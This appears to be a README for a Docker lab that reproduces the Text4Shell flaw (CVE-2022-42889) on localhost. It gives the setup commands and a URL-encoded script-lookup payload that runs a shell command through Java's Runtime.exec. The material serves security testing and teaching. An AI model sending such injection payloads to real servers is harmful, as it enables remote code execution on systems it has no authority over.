# Settinig up the environment

* First, we need to clone the GitHub repositories (I'm using [cyberhack255](https://github.com/cyberhack255))
```git clone https://github.com/cyberhack255/cve-2022-42889-text4shell-docker.git```

* Now we need to make sure that Maven is installed for creating jar:
```mvn clean install```

* Make sure that docker is installed and ready to go:
```sudo apt install -y docker.io```

* Building the docker image:
```docker build --tag=text4shell .```


* Starting the docker image to get it running:
```docker run -p 80:8080 text4shell```

* Check if it is running:
```
Go to the browser and search for http://localhost/text4shell/attack?search=
or
http://localhost/text4shell/attack?search=%24%7Bscript%3Ajavascript%3Ajava.lang.Runtime.getRuntime%28%29.exec%28%27touch%20%2Ftmp%2Ffoo%27%29%7D
```

# Video Demo:

https://drive.google.com/file/d/133kHDZG9lYr8KsQxeo8kDNb3QER-GMMj/view?usp=sharing




We are all done, use it for good :)














